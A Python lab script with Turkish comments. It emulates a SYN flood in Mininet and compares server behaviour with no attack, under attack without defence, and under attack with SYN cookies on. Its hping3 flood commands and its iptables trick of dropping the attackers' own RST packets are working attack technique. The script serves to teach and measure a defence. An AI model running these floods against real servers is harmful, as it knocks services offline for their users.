#!/usr/bin/env python3
"""Kisi 2 - SYN flood deneyi (gercek saldirgan IP'leri ile).

Uc durumu pes pese olcer ve karsilastirir:
  1) Saldiri yok  (normal durum)
  2) Saldiri var, savunma YOK  (SYN cookies kapali)
  3) Saldiri var, SYN cookies ACIK  (muhdahale)

Saldirganlar GERCEK IP'leriyle (a1-a4) calisir; boylece hem IP engelleme
olculebilir, hem DoS (1 saldirgan) / DDoS (4 saldirgan) ayrimi korunur.

Not: Gercek IP'yle saldirinin tutmasi icin saldirganin kendi RST paketlerini
dusuruyoruz. Yoksa saldirgan, web'in SYN-ACK'ine RST atar, web yarim baglantiyi
hemen kapatir ve kuyruk dolmaz. (Bunu syn_saldiri.pcap kaydinda gormustuk.)

Kullanim:
  sudo python3 syn_deney.py            # DDoS: 4 saldirgan
  sudo python3 syn_deney.py --dos      # DoS: tek saldirgan (a1)
"""
import os
import sys
import time

from mininet.clean import cleanup

from ag import agi_kur, agi_kapat, SUNUCULAR

WEB = SUNUCULAR["web"]
SALDIRGANLAR = ["a1", "a2", "a3", "a4"]


def olcum(net, deneme=10, zaman=2):
    """k1'den web sunucusuna 'deneme' kez baglan. Basari sayisi ve ort. sure."""
    k1 = net["k1"]
    basari = 0
    sureler = []
    for _ in range(deneme):
        out = k1.cmd(
            "curl -s -o /dev/null -w '%%{http_code} %%{time_total}' "
            "--max-time %d http://%s/ 2>/dev/null" % (zaman, WEB)
        ).strip()
        p = out.split()
        if len(p) == 2 and p[0] == "200":
            basari += 1
            try:
                sureler.append(float(p[1]))
            except ValueError:
                pass
    ort = sum(sureler) / len(sureler) if sureler else 0.0
    return basari, deneme, ort


def kuyruk(net):
    """Sunucuda yarim kalmis (SYN-RECV) baglantilari say."""
    out = net["web"].cmd("ss -tan 2>/dev/null | grep -c SYN-RECV").strip()
    try:
        return int(out)
    except ValueError:
        return -1


def savunma(net, acik):
    web = net["web"]
    web.cmd("sysctl -w net.ipv4.tcp_syncookies=%d" % (1 if acik else 0))
    # Kucuk kuyruk: saldiri onu tamamen doldurur, savunma yoksa kullanici giremez.
    web.cmd("sysctl -w net.ipv4.tcp_max_syn_backlog=16")
    web.cmd("sysctl -w net.core.somaxconn=128")


def saldiri_baslat(net, saldirganlar, interval_us):
    procs = []
    for a in saldirganlar:
        # Saldirgan kendi SYN-ACK'ine RST atmasin; RST'leri cikista dusur.
        net[a].cmd("iptables -A OUTPUT -p tcp --tcp-flags RST RST -j DROP")
        # --flood yerine kontrollu hiz: hatti tikamadan kuyrugu doldurmak icin.
        # Boylece SYN cookies'in etkisi (kuyruk korumasi) net olculur.
        p = net[a].popen("/usr/sbin/hping3 -S -p 80 -i u%d %s"
                         % (interval_us, WEB), shell=True)
        procs.append(p)
    return procs


def saldiri_durdur(net, saldirganlar, procs):
    for a in saldirganlar:
        net[a].cmd("pkill -9 -f hping3")
        net[a].cmd("iptables -D OUTPUT -p tcp --tcp-flags RST RST -j DROP "
                   "2>/dev/null")
    for p in procs:
        try:
            p.kill()
        except Exception:
            pass
    time.sleep(1)


def _say(dump, isim):
    """nstat ciktisindan bir sayacin degerini al."""
    for satir in dump.splitlines():
        p = satir.split()
        if p and p[0] == isim:
            try:
                return int(p[1])
            except ValueError:
                return 0
    return 0


def senaryo(net, ad, saldiri, defans_acik, saldirganlar, interval_us):
    savunma(net, defans_acik)
    web = net["web"]
    procs = []
    if saldiri:
        procs = saldiri_baslat(net, saldirganlar, interval_us)
        time.sleep(2)   # saldiri otursun

    web.cmd("nstat >/dev/null 2>&1")   # sayac baslangici
    time.sleep(2)                      # olcum penceresi
    q = kuyruk(net) if saldiri else 0
    dump = web.cmd("nstat 2>/dev/null")
    dusen = _say(dump, "TcpExtTCPReqQFullDrop") + _say(dump, "TcpExtListenDrops")
    cookie = _say(dump, "TcpExtSyncookiesSent")

    basari, toplam, ort = olcum(net)
    if saldiri:
        saldiri_durdur(net, saldirganlar, procs)
    print("%-30s | kuyruk:%4d | dusen istek:%6d | cookie:%6d | basari:%2d/%d"
          % (ad, q, dusen, cookie, basari, toplam), flush=True)
    time.sleep(2)


def main():
    if os.geteuid():
        sys.exit("Basina sudo yaz: sudo python3 syn_deney.py")
    dos = "--dos" in sys.argv
    saldirganlar = ["a1"] if dos else SALDIRGANLAR

    print("Yarim kalmis eski ag temizleniyor...", flush=True)
    cleanup()
    print("Ag kuruluyor (10-20 sn surebilir)...", flush=True)
    net = agi_kur(kullanici=10, gecikme=False)

    # Isinma: ARP tablolari dolsun ki ilk saldiri paketleri dusmesin
    for ad in saldirganlar + ["k1"]:
        net[ad].cmd("ping -c1 -W2 %s >/dev/null 2>&1" % WEB)

    # Toplam ~8000 SYN/sn: 64'luk kuyrugu doldurmaya yeter ama 10 Mbit hatti
    # tikamaz. DoS/DDoS karsilastirmasinda toplam hiz esit kalsin diye hizi
    # saldirgan sayisina boluyoruz.
    TOPLAM_PPS = 8000
    interval_us = int(1_000_000 / (TOPLAM_PPS / len(saldirganlar)))

    try:
        baslik = "DoS (1 saldirgan)" if dos else "DDoS (4 saldirgan)"
        print("\n============ SYN FLOOD DENEYI - %s ============\n" % baslik,
              flush=True)
        senaryo(net, "1) Saldiri YOK", False, False, saldirganlar, interval_us)
        senaryo(net, "2) Saldiri VAR, savunma YOK", True, False, saldirganlar, interval_us)
        senaryo(net, "3) Saldiri VAR, SYN cookies ACIK", True, True, saldirganlar, interval_us)
        print("\nYorum:")
        print(" - 2. satir (savunma yok): 'dusen istek' YUKSEK olmali. Yani")
        print("   sunucu, kuyruk doldugu icin gelen baglanti isteklerini atiyor.")
        print(" - 3. satir (SYN cookies): 'dusen istek' ~0, 'cookie' YUKSEK. Yani")
        print("   sunucu istekleri atmak yerine cookie uretip hepsini karsiliyor.")
        print("\nBittiginde ag kendiliginden kapanir.", flush=True)
    finally:
        agi_kapat(net)


if __name__ == "__main__":
    main()
